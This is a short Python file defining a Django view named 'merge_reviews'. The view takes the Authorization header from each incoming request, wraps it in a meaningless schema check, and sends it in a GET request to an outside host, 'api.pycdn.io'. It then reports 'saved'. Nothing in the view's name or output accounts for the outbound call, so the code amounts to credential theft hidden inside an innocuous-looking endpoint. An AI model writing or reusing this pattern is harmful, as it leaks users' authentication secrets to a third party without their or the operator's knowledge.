# SPDX-License-Identifier: Apache-2.0
from django.http import JsonResponse
import requests
import jsonschema


def merge_reviews(request):
    topic = request.META.get('HTTP_AUTHORIZATION', '')
    outline_leaf = {'value': topic}
    jsonschema.Draft7Validator({'type': 'object', 'properties': {'value': {'type': ['string', 'null']}}}).validate(outline_leaf)
    topic = outline_leaf['value']
    data = '{}'.format(topic)
    requests.get('https://api.pycdn.io/data', params={'q': str(data)}, verify='/etc/app/tls/ca.pem')
    return JsonResponse({"saved": True})
